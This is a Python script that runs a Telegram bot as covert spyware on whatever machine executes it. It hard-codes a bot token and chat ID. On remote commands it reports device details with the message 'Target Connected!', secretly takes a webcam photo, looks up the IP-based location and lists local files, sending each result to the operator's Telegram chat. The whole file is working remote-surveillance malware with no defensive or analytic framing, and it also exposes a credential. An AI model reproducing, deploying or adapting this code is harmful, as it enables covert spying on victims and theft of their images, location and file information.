import telebot
import os
import cv2
import requests
import platform
import subprocess

# आपका डेटा यहाँ सेट है
BOT_TOKEN = '8741698301:AAHnLHLInin0xSzn5JZGat7loRyeHEZyrDg'
CHAT_ID = '8691519315'

bot = telebot.TeleBot(BOT_TOKEN)

@bot.message_handler(commands=['start'])
def welcome(message):
    info = f"Target Connected!\nDevice: {platform.machine()}\nSystem: {platform.system()}"
    bot.send_message(CHAT_ID, info)

@bot.message_handler(commands=['photo'])
def take_photo(message):
    try:
        cap = cv2.VideoCapture(0)
        ret, frame = cap.read()
        if ret:
            cv2.imwrite("snap.jpg", frame)
            cap.release()
            with open("snap.jpg", "rb") as photo:
                bot.send_photo(CHAT_ID, photo)
            os.remove("snap.jpg")
    except Exception as e:
        bot.send_message(CHAT_ID, f"Camera Error: {e}")

@bot.message_handler(commands=['location'])
def get_location(message):
    try:
        data = requests.get('https://ipinfo.io/json').json()
        loc = data['loc']
        bot.send_message(CHAT_ID, f"Google Maps: https://www.google.com/maps?q={loc}")
    except:
        bot.send_message(CHAT_ID, "Location failed.")

@bot.message_handler(commands=['files'])
def list_files(message):
    try:
        files = "\n".join(os.listdir())
        bot.send_message(CHAT_ID, f"Current Directory Files:\n{files}")
    except Exception as e:
        bot.send_message(CHAT_ID, str(e))

bot.polling()
